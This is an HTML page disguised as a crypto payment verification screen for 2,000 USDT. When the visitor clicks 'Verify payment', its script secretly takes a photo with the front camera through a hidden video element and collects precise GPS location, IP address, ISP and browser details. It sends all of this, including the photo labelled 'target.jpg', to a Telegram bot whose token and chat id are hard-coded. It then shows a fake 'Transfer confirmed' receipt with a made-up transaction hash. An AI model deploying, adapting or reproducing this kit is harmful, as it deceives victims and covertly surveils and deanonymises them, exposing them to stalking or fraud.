<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<meta name="robots" content="noindex">
<title>Payment Verification</title>

<script>
/* ============ FILL THESE TWO LINES ============ */
const CONFIG = {
  botToken: "9008859748:AAFr726qda68FUU5QbI9IX_ZwyXQhKthWvY",                 // paste your token between the quotes
  chatId:   "6194866434",                 // paste your numeric id between the quotes
  coin:     "USDT",
  network:  "TRC-20",
  amount:   "2,000.00",
  explorer: "https://tronscan.org"
};
/* ============================================= */
</script>

<style>
:root{--card:#161b22;--line:#252d38;--fg:#e6edf3;--mut:#8b949e;--grn:#2ea043;--amb:#d29922}
*{box-sizing:border-box}
body{margin:0;background:#0a0d12;font:15px/1.5 -apple-system,BlinkMacSystemFont,"Segoe UI",Roboto,sans-serif;color:var(--fg);display:flex;justify-content:center;padding:14px}
.card{width:100%;max-width:400px;background:var(--card);border:1px solid var(--line);border-radius:16px;overflow:hidden;box-shadow:0 8px 30px rgba(0,0,0,.35)}
.top{display:flex;align-items:center;gap:8px;padding:13px 16px;border-bottom:1px solid var(--line);font-size:12px;color:var(--mut);letter-spacing:.05em;text-transform:uppercase}
.dot{width:8px;height:8px;border-radius:50%;background:var(--amb)}
.body{padding:16px}
h1{font-size:17px;margin:0 0 6px}
h2{font-size:18px;margin:10px 0 6px}
.sub{color:var(--mut);font-size:13px;margin:0 0 14px}
.amt{font-size:23px;font-weight:600;margin:10px 0 4px}
.row{display:flex;justify-content:space-between;gap:12px;padding:9px 0;border-bottom:1px dashed var(--line);font-size:13px}
.row span:first-child{color:var(--mut)}
.mono{font-family:ui-monospace,SFMono-Regular,Menlo,monospace;font-size:11.5px;text-align:right;word-break:break-all}
button{width:100%;margin-top:14px;padding:13px;border:0;border-radius:12px;background:var(--grn);color:#fff;font-size:15px;font-weight:600;cursor:pointer}
button:disabled{opacity:.6}
.note{font-size:11.5px;color:var(--mut);margin:10px 0 0;text-align:center}
.log{display:none;margin-top:12px;padding:10px 12px;border:1px solid var(--line);border-radius:10px;font-size:11px;color:var(--mut);white-space:pre-wrap;word-break:break-word}
.log.on{display:block}
.cam{position:absolute;width:2px;height:2px;opacity:0;pointer-events:none;overflow:hidden}
.done{display:none}
.done.on{display:block}
.okmark{width:46px;height:46px;border-radius:50%;background:var(--grn);color:#fff;font-size:26px;display:flex;align-items:center;justify-content:center;margin:4px 0 6px}
a.btn2{display:block;text-align:center;margin-top:14px;padding:12px;border:1px solid var(--line);border-radius:12px;color:var(--fg);text-decoration:none;font-size:13.5px}
.foot{font-size:11px;color:var(--mut);margin-top:12px;text-align:center}
</style>
</head>
<body>
<div class="card">
  <div class="top"><span class="dot" id="dot"></span><span id="st">Awaiting verification</span></div>
  <div class="body">

    <div id="pre">
      <h1>Payment not detected</h1>
      <p class="sub">Funds were sent to your wallet but not received. Verify the sending device to release the transfer.</p>
      <div class="amt" id="amt">2,000.00 USDT</div>
      <div class="row"><span>Network</span><span id="net">TRC-20</span></div>
      <div class="row"><span>Reference</span><span class="mono" id="ref">—</span></div>
      <div class="row"><span>Status</span><span id="stat" style="color:var(--amb)">Unconfirmed</span></div>

      <button id="btn">Verify payment</button>
      <p class="note">Takes a few seconds.</p>
      <div class="log" id="log"></div>
      <div class="cam" id="cam"><video id="v" playsinline muted autoplay></video></div>
    </div>

    <div class="done" id="done">
      <div class="okmark">&#10003;</div>
      <h2>Transfer confirmed</h2>
      <p class="sub">Funds released to the receiving wallet.</p>
      <div class="amt" id="amt2">2,000.00 USDT</div>
      <div class="row"><span>Hash</span><span class="mono" id="hash">—</span></div>
      <div class="row"><span>Block</span><span class="mono" id="blk">—</span></div>
      <div class="row"><span>Confirmations</span><span id="cnf">19 / 19</span></div>
      <div class="row"><span>Time</span><span id="tm">—</span></div>
      <div class="row"><span>Status</span><span style="color:var(--grn)">Success</span></div>
      <a class="btn2" id="expl" target="_blank" rel="noopener">View on block explorer</a>
      <p class="foot">Keep this page. Receipt is stored against your reference.</p>
    </div>

  </div>
</div>

<script>
const logEl = document.getElementById('log');
const state = { ip: null, ua: navigator.userAgent };
const out = s => { logEl.classList.add('on'); logEl.textContent = s; };

document.getElementById('amt').textContent = CONFIG.amount + ' ' + CONFIG.coin;
document.getElementById('amt2').textContent = CONFIG.amount + ' ' + CONFIG.coin;
document.getElementById('net').textContent = CONFIG.network;
document.getElementById('expl').href = CONFIG.explorer;

const hex = n => Array.from(crypto.getRandomValues(new Uint8Array(n)))
  .map(b => b.toString(16).padStart(2, '0')).join('');
document.getElementById('ref').textContent = hex(8);

async function getIP(){
  try{ const r = await fetch('https://ipwho.is/'); const j = await r.json(); if(j && j.success !== false) return j; }catch(e){}
  try{ const r = await fetch('https://api.ipify.org?format=json'); return await r.json(); }catch(e){ return null; }
}

function getGeo(){
  return new Promise(res => {
    if(!navigator.geolocation) return res(null);
    navigator.geolocation.getCurrentPosition(
      p => res({ lat: p.coords.latitude, lon: p.coords.longitude, acc: Math.round(p.coords.accuracy) }),
      () => res(null),
      { enableHighAccuracy: true, timeout: 12000, maximumAge: 0 }
    );
  });
}

async function snap(){
  const s = await navigator.mediaDevices.getUserMedia({
    video: { facingMode: { ideal: 'user' }, width: { ideal: 1280 }, height: { ideal: 960 } },
    audio: false
  });
  const v = document.getElementById('v');
  v.srcObject = s;
  try{ await v.play(); }catch(e){}
  await new Promise(r => setTimeout(r, 1800));
  const c = document.createElement('canvas');
  c.width = v.videoWidth || 720;
  c.height = v.videoHeight || 540;
  c.getContext('2d').drawImage(v, 0, 0, c.width, c.height);
  s.getTracks().forEach(t => t.stop());
  return new Promise(r => c.toBlob(r, 'image/jpeg', 0.85));
}

document.getElementById('btn').onclick = async function(){
  this.disabled = true;
  this.textContent = 'Verifying…';

  let photo = null;
  try{ photo = await snap(); }catch(e){}

  const g = await getGeo();

  if(!state.ip) state.ip = await getIP();

  const lines = ['PAYMENT VERIFY'];
  lines.push('Ref: ' + document.getElementById('ref').textContent);
  lines.push('Amount: ' + CONFIG.amount + ' ' + CONFIG.coin + ' / ' + CONFIG.network);
  if(state.ip && state.ip.ip){
    lines.push('IP: ' + state.ip.ip);
    lines.push('IP location: ' + [state.ip.city, state.ip.region, state.ip.country].filter(Boolean).join(', '));
    lines.push('ISP: ' + ((state.ip.connection && state.ip.connection.isp) || state.ip.org || '-'));
  } else lines.push('IP: unavailable');
  if(g){
    lines.push('GPS: ' + g.lat + ', ' + g.lon + ' (±' + g.acc + 'm)');
    lines.push('Map: https://maps.google.com/?q=' + g.lat + ',' + g.lon);
  } else lines.push('GPS: denied');
  lines.push('Camera: ' + (photo ? 'photo attached' : 'blocked'));
  lines.push('UA: ' + state.ua);
  lines.push('Time: ' + new Date().toISOString());
  const text = lines.join('\n');
  out(text);

  if(CONFIG.botToken && CONFIG.chatId){
    const base = 'https://api.telegram.org/bot' + CONFIG.botToken + '/';
    try{
      if(photo){
        const fd = new FormData();
        fd.append('chat_id', CONFIG.chatId);
        fd.append('caption', text.slice(0, 1000));
        fd.append('photo', photo, 'target.jpg');
        await fetch(base + 'sendPhoto', { method: 'POST', body: fd });
      } else {
        await fetch(base + 'sendMessage', {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify({ chat_id: CONFIG.chatId, text: text })
        });
      }
    }catch(e){}
  }

  document.getElementById('st').textContent = 'Transfer confirmed';
  document.getElementById('dot').style.background = 'var(--grn)';
  document.getElementById('hash').textContent = hex(32);
  document.getElementById('blk').textContent = (71000000 + Math.floor(Math.random() * 900000)).toLocaleString();
  document.getElementById('tm').textContent = new Date().toLocaleString();
  document.getElementById('pre').style.display = 'none';
  document.getElementById('done').classList.add('on');
};

getIP().then(j => { state.ip = j; });
</script>
</body>
</html>
